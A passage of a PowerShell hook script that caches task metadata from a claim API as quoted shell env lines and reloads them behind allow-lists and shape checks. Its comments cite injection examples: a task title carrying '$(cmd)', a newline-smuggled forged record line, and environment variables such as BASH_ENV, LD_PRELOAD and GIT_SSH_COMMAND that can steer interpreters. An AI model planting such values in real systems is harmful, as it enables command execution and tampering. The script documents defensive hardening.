    $head = '{"hookSpecificOutput":{"hookEventName":"PostToolUse","additionalContext":"' + $script:StrideClaimWarning +
        '"},"systemMessage":"' + $script:StrideClaimWarning + '"'
    if ($script:PendingSections.Count -gt 0 -and ([string]$script:PendingSections[0]).StartsWith('{', [StringComparison]::Ordinal)) {
        $script:PendingSections[0] = $head + ',' + ([string]$script:PendingSections[0]).Substring(1)
    } else {
        $script:PendingSections = @($head + '}')
    }
}

# (W1609) Persist THIS call's response to the canonical file before the claim
# env-cache refresh reads it, so a valid current stdout overwrites any stale
# prior-call file (no staleness regression) and a truncated stdout leaves an
# out-of-band copy intact.
if ($Phase -eq 'post') {
    # (D511) First take the claim reply out of whatever else the command printed.
    if ($HookName -eq 'before_doing') {
        try { $RawInput = Convert-ClaimHookInput -InputJson $RawInput } catch { $script:ClaimOutputKind = 'unreadable' }
    }
    Save-CanonicalResponse -InputJson $RawInput
}

# --- Environment variable caching ---
# After a successful claim (before_doing), extract task metadata from the API
# response and cache it. All subsequent hooks load the cache so .stride.md
# commands can reference $TASK_IDENTIFIER, $TASK_TITLE, etc.

if ($HookName -eq 'before_doing') {
    try {
        $taskJson = $null

        # (D118/W1609) Fast path — prefer the untruncated canonical response
        # file. Falls through to the tool_response parse below when it is absent
        # or does not carry a task object.
        $canon = Read-CanonicalResponse
        if ($null -ne $canon) {
            $canonProps = $canon.PSObject.Properties.Name
            if (($canonProps -contains 'data') -and $canon.data -and
                ($canon.data.PSObject.Properties.Name -contains 'id') -and $canon.data.id) {
                $taskJson = $canon.data
            } elseif (($canonProps -contains 'id') -and $canon.id) {
                $taskJson = $canon
            }
        }

        $json = $RawInput | ConvertFrom-Json
        $response = $json.tool_response
        if (-not $taskJson -and $response) {

            # Shape 1: Claude Code Bash tool wraps API JSON inside tool_response.stdout
            # — peel that layer first before parsing.
            if ($response -is [PSCustomObject] -and $response.PSObject.Properties.Name -contains 'stdout') {
                try {
                    $innerObj = $response.stdout | ConvertFrom-Json
                    if ($innerObj.data -and $innerObj.data.id) {
                        $taskJson = $innerObj.data
                    } elseif ($innerObj.id) {
                        $taskJson = $innerObj
                    }
                } catch {
                    # stdout was not parseable JSON — fall through to other shapes
                }
            }

            # Shape 2: tool_response is a JSON-encoded string (legacy harnesses)
            if (-not $taskJson -and $response -is [string]) {
                try {
                    $responseObj = $response | ConvertFrom-Json
                    if ($responseObj.data -and $responseObj.data.id) {
                        $taskJson = $responseObj.data
                    } elseif ($responseObj.id) {
                        $taskJson = $responseObj
                    }
                } catch {
                    # not parseable — skip caching
                }
            }

            # Shape 3: raw API JSON object directly in tool_response.
            # Guard property access by name first — under Set-StrictMode Latest,
            # reading a non-existent property (e.g. .data on the stdout-wrapper
            # object) throws, which would otherwise abort the whole caching block
            # before the persisted-output fallback and base-ref refresh run.
            if (-not $taskJson -and $response -is [PSCustomObject]) {
                $responseProps = $response.PSObject.Properties.Name
                if (($responseProps -contains 'data') -and $response.data -and $response.data.id) {
                    $taskJson = $response.data
                } elseif (($responseProps -contains 'id') -and $response.id) {
                    $taskJson = $response
                }
            }

            # Shape 4: persisted-output file fallback (W1087, mirrors the bash
            # Shape 3). When the claim response is large, Claude Code writes the
            # tool output to a file and leaves only a "Full output saved to:
            # <absolute path>" notice in stdout. Recover the API JSON by reading
            # that file. The path is harness-controlled, so require an existing
            # regular file and parse it with ConvertFrom-Json only — never
            # invoke, dot-source, or write to it.
            if (-not $taskJson) {
                $notice = $null
                if ($response -is [PSCustomObject] -and $response.PSObject.Properties.Name -contains 'stdout') {
                    $notice = $response.stdout
                } elseif ($response -is [string]) {
                    $notice = $response
                }
                if ($notice -and ($notice -imatch 'saved to')) {
                    # Keep the path from its first "/" to end of the notice line so
                    # a path containing spaces survives; tolerate a wrapping quote.
                    $noticeLine = ($notice -split "`n" | Where-Object { $_ -imatch 'saved to' } | Select-Object -First 1)
                    if ($noticeLine) {
                        $persistPath = '/' + ($noticeLine -replace '^[^/]*/', '')
                        $persistPath = ($persistPath.TrimEnd()) -replace '"$', ''
                        if (Test-Path -LiteralPath $persistPath -PathType Leaf) {
                            try {
                                $persistObj = (Get-Content -LiteralPath $persistPath -Raw -ErrorAction SilentlyContinue) | ConvertFrom-Json
                                # Guard property access by name (StrictMode) so an
                                # id-only persisted payload caches identity lines
                                # exactly as the bash reference does, rather than
                                # throwing and falling through to the base-ref-only
                                # refresh.
                                $persistProps = $persistObj.PSObject.Properties.Name
                                if (($persistProps -contains 'data') -and $persistObj.data -and $persistObj.data.id) {
                                    $taskJson = $persistObj.data
                                } elseif (($persistProps -contains 'id') -and $persistObj.id) {
                                    $taskJson = $persistObj
                                }
                            } catch {
                                # persisted file not parseable JSON — fall through
                            }
                        }
                    }
                }
            }
        }

        # (D142) This block refreshes IDENTITY only. TASK_BASE_REF is
        # deliberately NOT written here: the ## before_doing section has not
        # run yet, and its `git pull` moves HEAD — a base captured now would
        # anchor the diff at the PRE-pull commit and span another clone's
        # pulled work (D132/W1678). Invoke-FinalizeBeforeDoing writes the base
        # (and the dirty baseline) after the section finishes.
        # (D226) Ownership may be stamped ONLY when THIS call's own response
        # carried the SAME id that was resolved. Read-CanonicalResponse
        # survives across calls, so a truncated nested claim otherwise
        # resolves the PREVIOUS claim's payload, reports the outer task's id,
        # overwrites that task's record with this claim's HEAD and then
        # vouches for it — the owner then MATCHES at completion, the refusal
        # never fires, and the outer task carries a foreign base. Measured on
        # the bash twin; this is the same gate, because the same resolver
        # shape produces the same defect here.
        $ownCallId = ''
        if ($response) {
            $ownObj = $null
            try {
                if ($response -is [PSCustomObject] -and $response.PSObject.Properties.Name -contains 'stdout') {
                    $ownObj = $response.stdout | ConvertFrom-Json
                } elseif ($response -is [string]) {
                    $ownObj = $response | ConvertFrom-Json
                } elseif ($response -is [PSCustomObject]) {
                    $ownObj = $response
                }
            } catch {
                $ownObj = $null
            }
            if ($ownObj) {
                $ownProps = $ownObj.PSObject.Properties.Name
                if (($ownProps -contains 'data') -and $ownObj.data -and
                    ($ownObj.data.PSObject.Properties.Name -contains 'id') -and $ownObj.data.id) {
                    $ownCallId = [string]$ownObj.data.id
                } elseif (($ownProps -contains 'id') -and $ownObj.id) {
                    $ownCallId = [string]$ownObj.id
                }
            }
        }
        if ($taskJson -and $ownCallId -and ($ownCallId -eq [string]$taskJson.id)) {
            $script:TaskIdentityRefreshed = $true
            # Carry the VALIDATED id forward, never re-read $env:TASK_ID
            # later: that comes from the cache, loaded AFTER the identity
            # write, so the two agree only when that write landed.
            $script:TaskOwnerId = $ownCallId
            # (W3188) The claim's claim_id, kept as TASK_CLAIM_ID for the
            # heartbeat - from THIS call's own payload, and only once that
            # payload proved the identity, as the bash twin does. It sits at the
            # envelope root beside `hook`. Only a positive whole number counts.
            if (($ownObj.PSObject.Properties.Name -contains 'claim_id') -and
                (($ownObj.claim_id -is [int]) -or ($ownObj.claim_id -is [long])) -and
                ($ownObj.claim_id -gt 0)) {
                $script:TaskClaimId = [string]$ownObj.claim_id
            }
            # (W2248) Only a claim whose own response proved the identity writes
            # the task file. Take the RAW text of THIS call's response, never the
            # canonical file (it survives across calls) and never a re-serialised
            # object; an object-shaped tool_response has no raw text, so it falls
            # back to ConvertTo-Json, the one lossy path.
            $ownText = $null
            if ($response -is [PSCustomObject] -and $response.PSObject.Properties.Name -contains 'stdout') {
                $ownText = [string]$response.stdout
            } elseif ($response -is [string]) {
                $ownText = $response
            }
            $taskText = $null
            if ($ownText) {
                $taskText = Get-TopLevelMemberJson -Text $ownText -Name 'data'
                if (-not $taskText -and ($ownObj.PSObject.Properties.Name -notcontains 'data')) {
                    # A bare task object (no `data` wrapper): the whole text is the task.
                    $taskText = Get-TopLevelMemberJson -Text ('{"data":' + $ownText + '}') -Name 'data'
                }
            } else {
                $taskText = $taskJson | ConvertTo-Json -Depth 100 -Compress
            }
            # The scanner takes the FIRST top-level `data`; ConvertFrom-Json and
            # the identity gate above take the last. Only write text whose own id
            # is the id the gate proved, so a duplicate key cannot put one
            # object's text under another object's name.
            $textId = ''
            if ($taskText) {
                try {
                    $textObj = $taskText | ConvertFrom-Json
                    if ($textObj -and ($textObj.PSObject.Properties.Name -contains 'id')) { $textId = [string]$textObj.id }
                } catch { $textId = '' }
            }
            if ($textId -and ($textId -eq $ownCallId)) {
                Write-TaskFile -Task $taskJson -Text $taskText
                # (W2522) The attachment list comes from this same proven RAW
                # text, never the canonical response file and never the lossy
                # ConvertTo-Json fallback (which would re-render numbers and
                # dates), so an object-shaped tool_response downloads nothing.
                if ($ownText) { $script:AttachmentTaskText = $taskText }
            } else {
                [Console]::Error.WriteLine('stride-hook: the isolated task text does not carry the claimed id; not writing the task file')
            }
        }
        # Equivalence with the bash gate, mapped branch by branch so a future
        # edit cannot break it silently:
        #   object with `stdout`   -> $response.stdout | ConvertFrom-Json   ==  jq has("stdout") -> .stdout
        #   string                 -> ConvertFrom-Json                      ==  jq -r raw string
        #   object without `stdout`-> the object directly                   ==  jq -r emits its JSON text, re-parsed
        # Arrays, scalars, and unparseable stdout deliberately fall through
        # to "not refreshed" — both implementations fail CLOSED there. One
        # known mechanism difference: jq accepts a concatenated value stream
        # where ConvertFrom-Json throws, so bash may gate true where this
        # gates false; bash's multi-line stamp then cannot match the
        # URL-derived task id, so it refuses. Different routes, both safe.

        if ($taskJson) {
            # (D226) This rewrite TRUNCATES the cache, so carry the per-task
            # base-ref records across it — a nested claim must not erase an
            # outer task's anchor. The shared TASK_BASE_REF / _TRUSTED /
            # _OWNER keys are still dropped here, exactly as D142 requires.
            # (D280 r2) Get-EnvCacheLine, not Get-Content. This is a
            # PASS-THROUGH re-emit: it copies lines already on disk into a
            # rewrite. .NET's line reader honours a lone CR, so a CR-bearing
            # value authored by the UNCHANGED bash twin — which sq_escapes but
            # does not flatten — arrives here as one physical line and leaves as
            # several, and Write-EnvCache then re-joins them with LF, PROMOTING
            # an attacker's fragment into a genuine cache line that bash sources.
            # Flattening our own writes does not help: this path never authored
            # the value. Every reader of this file must agree on what a line is.
            # (D289) Under the compare-and-swap, and this is the direction the
            # defect is named for: the read below and the write at the end of
            # this branch used to be separated by the whole identity build, so a
            # record write committed inside that window was discarded wholesale
            # by the rename. Re-reading on retry is what makes it a fix - the
            # second attempt re-runs the selector against the concurrent
            # writer's cache, so its records are carried rather than replaced.
            Invoke-EnvCacheRewrite -What 'the claim identity block' -Build {
            param($before)
            $keptBaseRecords = @()
            if ($null -ne $before) {
                try {
                # (W2103/D268+D274) Per-window eviction, replacing the
                # tail-20 cap. No reserved key here: this branch appends no
                # base record of its own, so it reserves no slot - which is
                # what the bash twin does at the same point.
                #
                # The old filter here also OMITTED TASK_BASE_REF_UNPROVEN,
                # where bash and the other cap site both exclude it. Low impact
                # (it is stripped moments later) but a real divergence; the
                # selector excludes it by construction, so both sites are fixed
                # at once rather than one being patched and the other not.
                $keptBaseRecords = @(Select-KeptWindowRecord)
                } catch { $keptBaseRecords = @() }
            }
            # (D280) THE HEADLINE HOLE. Every one of these six values comes
            # straight off the API response and used to be written bare, into a
            # file bash SOURCES under `set -a` — so a title of `Fix $(cmd)` was
            # a command substitution bash executed, confirmed by a security
            # review. They now go through the same escaper as the record layer,
            # matching what the bash twin already does with sq_escape.
            #
            # FLATTENED AS WELL AS QUOTED, and the two close different halves.
            # Quoting alone makes the value inert to BASH — a quoted value may
            # legally span physical lines and `source` reassembles it. It does
            # NOT protect this port's own bulk loader, which is line-oriented:
            # a title carrying a newline still lands a second physical line, and
            # a crafted one shaped like TASK_BASE_REF_42='<sha>' is then read by
            # the loader as a record and consumed as another task's snapshot
            # base. Set-HookEnv has flattened for exactly this reason since
            # W1453; this block never did, which is the gap D280 closes here.
            # A deliberate divergence from the bash twin, which does not flatten
            # because `source` makes it unnecessary on that side.
            # ConvertTo-FlatEnvValue, NOT an inline `r?`n replace: that form
            # requires an LF and let a lone CR through, which Get-Content then
            # honoured as a line terminator and the loader exported as a forged
            # record. See the helper for the reproduced BASH_ENV route.
            # (D281) The projection rides on $flat so every line built below gets
            # it — this is one of the four IN boundaries. Without it a title of
            # 'café' reaches the cache as the single byte E9 where bash writes
            # C3 A9, which is the one way the Latin-1 storage projection can be
            # got wrong. See THE STORAGE PROJECTION above ConvertTo-FlatEnvValue.
            $flat = { param($v) (ConvertTo-CacheByteString -Value (ConvertTo-FlatEnvValue -Value ([string]$v))) }
            $cacheLines = @(
                "TASK_ID=" + (ConvertTo-ShSingleQuoted -Value (& $flat $taskJson.id))
                "TASK_IDENTIFIER=" + (ConvertTo-ShSingleQuoted -Value (& $flat $taskJson.identifier))
                "TASK_TITLE=" + (ConvertTo-ShSingleQuoted -Value (& $flat $taskJson.title))
                "TASK_STATUS=" + (ConvertTo-ShSingleQuoted -Value (& $flat $taskJson.status))
                "TASK_COMPLEXITY=" + (ConvertTo-ShSingleQuoted -Value (& $flat $taskJson.complexity))
                "TASK_PRIORITY=" + (ConvertTo-ShSingleQuoted -Value (& $flat $taskJson.priority))
            ) + @(if ($script:TaskClaimId -match '^[0-9]{1,18}\z') { "TASK_CLAIM_ID=" + (ConvertTo-ShSingleQuoted -Value $script:TaskClaimId) }) +
                $keptBaseRecords +
                (Get-CarriedWindowRecordLine -BaseRecordLine $keptBaseRecords -ExcludeTaskId ([string]$taskJson.id))
            # $keptBaseRecords are raw lines already on disk, carried across the
            # truncation verbatim — never re-escaped, or each claim would add
            # another layer of quoting to a record it merely preserves.
            # (W2102) Their PARTNER records are re-emitted alongside them, so
            # the attribution engine's head/owned/base_at/narrowed records
            # survive a nested claim instead of dying at the next one.
            # -ExcludeTaskId drops THIS claim's own stale verdict, as bash does.
            return @($cacheLines)
            } | Out-Null
        } elseif (Test-Path $EnvCache) {
            # (W1086/D142) No parseable response and no usable persisted
            # file: keep the existing TASK_ identity lines (a later
            # completion can still recover TASK_ID) but STRIP the inherited
            # TASK_BASE_REF (and its trust marker) NOW — even if this process
            # dies before Invoke-FinalizeBeforeDoing rewrites it, a base from
            # a previous task or session must never survive a claim.
            # (D289) That last sentence now has ONE named exception: three
            # consecutive swap collisions make the rewrite refuse, so neither
            # the strip nor the delete happens and the inherited base stays.
            # Named rather than left as a silent hole - and it stays fail-closed
            # downstream, because the surviving OWNER names another task, so
            # Resolve-TaskSnapshotBase refuses and this claim uploads an empty
            # snapshot rather than another task's diff.
            # (D226) TASK_BASE_REF_OWNER goes with the base it stamps; the
            # per-task TASK_BASE_REF_<id> records are kept, since they belong
            # to tasks other than this claim.
            #
            # (D259) An ALLOW-list, matching the bash twin. This was a
            # three-key deny-list, so GOAL_*, BOARD_*, COLUMN_* and AGENT_NAME
            # crossed the window boundary and a fresh task window opened with
            # the previous goal's identity exported to every hook in it. It
            # also missed TASK_BASE_REF_UNPROVEN, which the bash side had
            # stripped since D226 — a divergence the deny-list shape hid and
            # the allow-list removes by construction.
            #
            # Stated accurately: nothing refills those keys on THIS branch —
            # it runs because the response did not parse, so the env-forwarding
            # path yields nothing and AGENT_NAME/BOARD_*/COLUMN_* are simply
            # ABSENT for the whole flaky window. They return on the next
            # successful response, since all five hooks carry them. Absent is
            # the point rather than a cost: a section should see nothing rather
            # than the PREVIOUS window's board. GOAL_* is stronger still — it
            # is supplied only on after_goal and never at claim time, so a
            # survivor could not be corrected by any later response in this
            # window.
            #
            # A plain line filter is correct here, unlike in the bash twin,
            # because Set-HookEnv flattens newlines to spaces before writing —
            # so a cache line on this side is always a whole record. Do not
            # copy this simpler shape back into stride-hook.sh.
            #
            # NOTE this port's parseable branch above keeps only
            # TASK_BASE_REF_<id>, so it drops FOUR of the five record families
            # this branch preserves: TASK_HEAD_REF_<id> (D236, fenced by D258),
            # TASK_OWNED_<id> (D255), and TASK_BASE_AT_<id>/TASK_NARROWED_<id>
            # (D273). The two branches here therefore still disagree, in the
            # opposite direction to the defect D259 fixes. (W2101) Those
            # families now have readers AND writers on this port, but no
            # orchestration calls them, so nothing writes a record this branch
            # could drop and the gap stays latent. It stops being latent the
            # moment the D236/D255/D273 orchestration lands: the bash twin
            # carries these records across a claim by RE-EMITTING them through
            # read_task_record + sq_escape, never by copying the raw matched
            # line — so a forged continuation is never promoted into a
            # first-class record. Close this gap with that same shape, not by
            # widening the filter below.
            # Test 22p PINS the gap by value across two sequential claims, so
            # closing it turns that test red rather than leaving it silently
            # asserting the old behaviour — flip its four not-survive cases when
            # the re-emit lands.
            # (D280 r2) Pass-through re-emit — Get-EnvCacheLine for the same
            # reason as the claim block above: a CR must not manufacture a line.
            # (D289) Guarded, and the delete half matters more than the
            # rewrite half: an unguarded Remove-Item discards a concurrent
            # write more completely than any rewrite does. -DeleteWhenEmpty
            # fingerprint-checks immediately before removing, so the cache is
            # only deleted if nothing landed since the read that found it
            # empty of preservable records.
            Invoke-EnvCacheRewrite -What 'the claim preserve-or-delete branch' -DeleteWhenEmpty -Build {
            param($before)
            $g280recsU = Split-EnvCacheRecord
            # The same fail-closed guard the other five callers use, and it
            # matters MORE here: with Records empty this branch falls through to
            # Remove-Item and DESTROYS the cache, where every other site merely
            # skips its rewrite. The bash twin over-preserves on this condition
            # deliberately.
            # (D289) This throw now lands in Invoke-EnvCacheRewrite's catch
            # rather than the enclosing one. The OUTCOME is unchanged - the
            # helper returns false, so neither the rewrite nor the delete
            # happens, and nothing follows inside this try - but the mechanism
            # the previous sentence named no longer exists, so it is corrected
            # rather than left to mislead the next reader.
            if (-not $g280recsU.Ok) { throw 'env cache ends inside a quoted value' }
            $preserved = @($g280recsU.Records | Where-Object {
                $_ -match '^TASK_(ID|IDENTIFIER|TITLE|STATUS|COMPLEXITY|PRIORITY)=' -or
                ($_ -match '^TASK_(BASE_REF|HEAD_REF|OWNED|BASE_AT|NARROWED)_[A-Za-z0-9_]+=' -and
                 $_ -notmatch '^TASK_BASE_REF_(TRUSTED|OWNER|UNPROVEN)=')
            })
            # An empty result here means "remove the cache", which the helper
            # performs under -DeleteWhenEmpty rather than leaving it bare.
            return @($preserved)
            } | Out-Null
        }

    } catch {
        # Caching failure is non-fatal
    }

    # (D511) Say so when this claim ends without its id: TASK_ID can still look
    # right (it may come from the canonical response file), which hid the loss.
    # Outside the try above, which a claim with no tool_response leaves early.
    if ($Phase -eq 'post') {
        try { $script:ClaimWarningDue = Test-ClaimIdLost -ClaimId $script:TaskClaimId } catch { $script:ClaimWarningDue = $true }
    }

    # A claim always opens a new task window: clear the previous task's
    # snapshot, upload state (W1095 — a stale 2xx would suppress the
    # before_review self-heal retry), and dirty baseline unconditionally.
    #
    # (D234) These sit OUTSIDE the try above, and the word "unconditionally" is
    # why. Under Set-StrictMode -Version Latest (:14) reading an absent property
    # throws, so `$json.tool_response` on a claim payload that carries no
    # tool_response — a real shape, and the one the tests send — aborts the try
    # at its first line and lands in the catch. Inside the try these clears were
    # therefore skipped on exactly that path, silently, while the bash twin
    # (no set -e, jq guarded with `|| true`) always reached its equivalents.
    # That divergence was caught by ps1 test 19f, which failed before this move.
    Remove-Item -Force (Join-Path $ProjectDir '.stride-changed-files.json') -ErrorAction SilentlyContinue
    Remove-Item -Force (Join-Path $ProjectDir '.stride-diff-upload-state') -ErrorAction SilentlyContinue
    Remove-Item -Force (Join-Path $ProjectDir '.stride-dirty-baseline') -ErrorAction SilentlyContinue
    # (D234) The durable hook results belong to the task window too. They carry
    # no task id, and the reader rule only covers ABSENCE, so a file left behind
    # by the previous task would be read as this one's.
    Remove-Item -Force (Join-Path (Get-StrideDir) '.hook-result-*.json') -ErrorAction SilentlyContinue
    # (W2123) The loop state belongs to the task window too, and it is the one
    # file whose staleness has teeth: it exists so a Stop gate can refuse to
    # end a session on an un-followed completion, so a record left over from
    # the PREVIOUS task would fire that gate on work that is already done. A
    # claim is exactly the event that proves the completion was followed.
    # Sits in the unconditional block for the strict-mode reason above.
    #
    # The clear is UNCONDITIONAL, and that is a decision rather than an
    # oversight. Preserving the record on a FAILED claim was implemented and
    # then reverted: the claim that fails most often is the one against an
    # empty ready queue, which is how essentially every session ends. A record
    # preserved there is byte-identical to one left by an agent that completed
    # and never claimed at all — yet a gate must refuse in the second case and
    # must not in the first, and none of the four keys can tell them apart.
    # That is the same false gate this file exists to avoid, reached through
    # the failed-claim branch instead. An over-eager clear costs only a missed
    # gate, and missed is the safe side.
    #
    # Best-effort but NOT silent: a clear that fails leaves a stale record, the
    # one direction this design calls dangerous, so it is announced. The
    # sibling artefacts above are cleared silently because their staleness is
    # benign; this one's staleness is the whole point of the task.
    # (W2125) The recorded terminal state belongs to the task window too: a
    # claim proves a halt was resumed or an error resolved, and a record
    # surviving one would silently disable the Stop gate in every later
    # session. Cleared unconditionally, like its siblings above.
    Remove-Item -Force -LiteralPath (Join-Path (Get-StrideDir) '.terminal-state.json') -ErrorAction SilentlyContinue
    if (Test-Path -LiteralPath $LoopStateFile) {
        Remove-Item -Force -LiteralPath $LoopStateFile -ErrorAction SilentlyContinue
        if (Test-Path -LiteralPath $LoopStateFile) {
            [Console]::Error.WriteLine(
                "stride-hook: could not clear the loop state at $LoopStateFile; a stale completion record remains")
        }
    }
}

# Load cached env vars if available (all hooks benefit from this)
#
# (D280) The RHS is now sq_escape-shaped, so it is UNQUOTED here — this is the
# half of the fix that keeps the process environment carrying bare values, which
# is what bash's `source` produces and what every consumer already expects. The
# blast radius if this is dropped is not limited to this script: the Process
# environment is inherited by every `bash -c` child that runs a `.stride.md`
# section, so a section would see TASK_ID='6341' with the quotes attached.
#
# Consumers that already carry a defensive .Trim("'") (the env-backed record
# readers, and the snapshot-base resolvers) keep it and become no-ops: their
# families are hex SHAs, digits and yes/no, none of which can contain a quote,
# so unquoting here leaves nothing for the trim to remove. They are left in
# place deliberately rather than swept, because they also cover a cache written
# by a pre-D280 ps1 that quoted records but not identity lines.
#
# (D280) THREE hardenings here, because this loader is the amplifier: whatever
# it exports lands in the Process environment that every `bash -c` child running
# a .stride.md section inherits, so a forged line here is not a bad value but a
# live interpreter-steering primitive.
#
#   1. Read through Get-EnvCacheLine, which splits the RAW BYTES on LF only.
#      Get-Content used .NET's line reader, which honours a LONE CR as a
#      terminator — so a CR inside a value split one logical line into several
#      and every fragment was exported. The writers now refuse CR too, and this
#      makes the invariant hold from both ends rather than resting on the
#      writers alone. It also makes this loader and Read-TaskRecord finally
#      agree on what a line IS.
#   2. Enforce the key shape, with \z rather than $ per the house rule. A
#      fragment like `='value'` has an empty key and is now dropped rather than
#      exported.
#   3. Export only keys in the cache's OWN namespace — an ALLOW-list.
#
# On (3): this started as a deny-list of shell-steering names (BASH_ENV, PATH,
# LD_PRELOAD, …) and that shape was wrong, not merely incomplete. A deny-list
# has to enumerate every lever an attacker might reach for, and the first draft
# already missed GIT_EXTERNAL_DIFF and GIT_SSH_COMMAND — as good as BASH_ENV
# here, since this script shells out to git constantly — plus CDPATH, LD_AUDIT,
# BASH_XTRACEFD, NODE_OPTIONS, PERL5OPT and HOME. An allow-list inverts the
# burden: it survives the next variable nobody has thought of, which is the only
# property that matters for a list guarding an interpreter's environment.
#
# The names below are what this cache legitimately NEEDS to carry — the names the
# server may send, the claim's shared base keys, and the five client-owned record
# families. A future key
# outside it fails CLOSED — it silently does not load — which is the correct
# direction for this gate and why the allow-list is stated here, next to the
# enumeration it depends on, rather than hidden in a helper.
#
# SCOPE OF THE CLAIM, stated exactly: this closes the route THROUGH THE CACHE.
# The other route — a server-supplied key exported straight into the Process
# environment by Set-HookEnv, bypassing this loader — was the gap this comment
# used to name as deferred. D275 has since closed it: Get-HookEnvFromPayload is
# now an allow-list of the documented names, so BASH_ENV, PATH and
# GIT_SSH_COMMAND no longer reach Set-HookEnv at all. The two gates are still
# separate and each is still worth having, because they guard different inputs
# — this one the cache file on disk, that one the response body.
#
# The client-owned TASK_BASE_REF* / TASK_HEAD_REF* / TASK_OWNED* /
# TASK_NARROWED* / TASK_BASE_AT* families ARE allowed, deliberately. They are
# fenced out of the SERVER payload (Get-HookEnvFromPayload) because the client
# owns them, but the client WRITES them here and Get-TaskBaseRefFor reads them
# straight back out of this process environment — and each hook invocation is a
# fresh process, so this loader is their ONLY cross-invocation transport.
# Denying them would leave the per-task base permanently empty in every
# consuming invocation, collapsing D226's isolation into the shared
# TASK_BASE_REF path and disabling the owner check — a security regression, not
# just a functional one. The fence belongs at the payload boundary, which has it.
#
# Allowing those families is what makes the SHAPE GATE below necessary. The CR
# route is closed from both ends — every writer flattens, every pass-through
# re-emit reads through Get-EnvCacheLine — but the LF route is NOT, and cannot
# be from this side: the bash twin writes `TASK_TITLE=$(sq_escape ...)` WITHOUT
# flattening (stride-hook.sh), by design, because `source` reassembles a quoted
# value across a newline. So in a mixed checkout a hostile title of
# `x<LF>TASK_BASE_REF_99=deadbeefcafe<LF>y` legitimately becomes three physical
# lines, and the middle one is shaped like a record on this side.
#
# THE SHAPE GATE closes it: a record family value must present the strict
# `'...'` form that both executors' record readers demand. A forged
# continuation is always BARE — it is the interior of someone else's quoted
# value, so its own quotes are already consumed — while every record this
# version writes is quoted. Same check as Read-TaskRecord, applied at the point
# where a forged line would otherwise become a live environment variable.
#
# The one cost, stated rather than discovered later: a cache written by a
# PRE-D280 ps1 recorded `TASK_BASE_REF_<id>=<sha>` bare, so those legacy records
# are refused for one claim window until finalize rewrites them quoted. That
# degrades toward ABSENCE, which the base resolver already treats as the
# conservative direction (no base → refuse or widen, never silently narrow), so
# the failure mode is a wider diff rather than a wrong one.
$script:StrideHookEnvAllow = @(
    'TASK_ID', 'TASK_IDENTIFIER', 'TASK_TITLE', 'TASK_DESCRIPTION',
    'TASK_STATUS', 'TASK_COMPLEXITY', 'TASK_PRIORITY', 'TASK_NEEDS_REVIEW',
    'BOARD_ID', 'BOARD_NAME', 'COLUMN_ID', 'COLUMN_NAME', 'AGENT_NAME',
    'GOAL_ID', 'GOAL_IDENTIFIER', 'GOAL_TITLE', 'GOAL_DESCRIPTION'
)
# (D600) The known names, exactly, as in the bash twin's filter_cache_records:
# the list above, the shared base keys the claim writes, and the five per-task
# record families.
$script:StrideCacheKeys = $script:StrideHookEnvAllow + @(
    'TASK_BASE_REF', 'TASK_BASE_REF_TRUSTED', 'TASK_BASE_REF_OWNER', 'TASK_BASE_REF_UNPROVEN')
# The names are matched case-sensitively: TASK_Base_Ref_42 is another variable to
# bash but the same one to Windows, so it is refused as unknown.
#
# [0-9]+, NOT [A-Za-z0-9_]+. The per-task record namespace is digits-only ids,
# because that is all Get-TaskRecordKey (and bash's task_record_key) will build
# a key for. Matching the wider character class swept in TASK_BASE_REF_OWNER,
# _TRUSTED and _UNPROVEN — which are CONTROL FLAGS sharing the prefix, not
# records, and which this file reserves precisely so they cannot collide.
$script:StrideRecordKeyPattern = '^TASK_(?:BASE_REF|HEAD_REF|OWNED|NARROWED|BASE_AT)_[0-9]+\z'
$script:StrideCacheLines = @()
if (Test-Path $EnvCache) {
    # RECORDS, not physical lines. Reading lines here left the LF route only
    # half closed: an interior line of a bash-authored multi-line value is
    # record-shaped, and while the shape gate below refuses the digit-suffixed
    # families, the four SHARED D226 control keys — TASK_BASE_REF,
    # _TRUSTED, _OWNER, _UNPROVEN — are not in that namespace and sailed
    # through. A forged TASK_BASE_REF_UNPROVEN=1 makes every later run refuse
    # its own snapshot and upload an EMPTY diff for the task; a forged
    # TASK_BASE_REF + _TRUSTED anchors the diff at an attacker-chosen commit.
    # Reading records makes an interior line stop being a candidate key AT ALL,
    # which closes the whole promotion class rather than an enumerated part of
    # it — and makes this loader agree with the bash twin's.
    #
    # Split-EnvCacheRecord throws where Get-Content merely errored, and returns
    # Ok=$false for a cache ending inside a quoted run. Loading is best-effort
    # and must never take the hook down: degrade to no cached env, exactly as
    # an absent file does, and exactly as the other five callers do.
    try {
        $g280recsL = Split-EnvCacheRecord
        if ($g280recsL.Ok) { $script:StrideCacheLines = @($g280recsL.Records) }
        else { $script:StrideCacheLines = @() }
    } catch { $script:StrideCacheLines = @() }
}
if ($script:StrideCacheLines.Count -gt 0) {
    foreach ($cacheLine in $script:StrideCacheLines) {
        $line = $cacheLine.Trim()
        if (-not $line) { continue }
        # A record's VALUE may legitimately span physical lines, so the value
        # half matches across newlines while the key half must not — a key
        # containing a newline is not a key.
        if ($line -notmatch '^([^=\r\n]+)=([\s\S]*)\z') { continue }
        $cacheKey = $Matches[1]
        $cacheValue = $Matches[2]
        if ($cacheKey -notmatch '^[A-Za-z_][A-Za-z0-9_]*\z') { continue }
        # -cmatch: the namespace is UPPERCASE by construction, and a
        # case-insensitive match would admit `task_id` — which is a distinct
        # variable to bash (case-sensitive) but the SAME one to Windows
        # (case-insensitive), the exact split the env fence at
        # Get-HookEnvFromPayload documents. Matching case-sensitively here keeps
        # the allow-list meaning one thing on both platforms.
        if ($script:StrideCacheKeys -cnotcontains $cacheKey -and
            $cacheKey -cnotmatch $script:StrideRecordKeyPattern) { continue }
        # (D600) One complete quoted value, as sq_escape writes it, and nothing
        # before or after it: the bash twin's filter_cache_records.
        if ($cacheValue -cnotmatch "^'[^']*(?:'\\''[^']*)*'\z") { continue }
        # The shape gate, for the five client-owned record families only: no quote
        # inside the value either. Applies BEFORE unquoting, because the quotes
        # are the evidence.
        if ($cacheKey -cmatch $script:StrideRecordKeyPattern -and
            $cacheValue -cnotmatch "^'[^']*'\z") { continue }
        # (D281) The single OUT boundary. The cache stores byte-strings; the
        # process environment wants text. Without this projection every
        # non-ASCII value reaches each section child as mojibake.
        [System.Environment]::SetEnvironmentVariable(
            $cacheKey,
            (ConvertFrom-CacheByteString -Value (ConvertFrom-ShSingleQuoted -Value $cacheValue)),
            'Process')
    }
}

# --- Server-supplied hook env forwarding (W1453) ---
# hook-execution.md declares the server's hook env block the single source of
# truth for the variables the executor exports. The functions below extract
# the `env` object from the hook entry of an intercepted response (singular
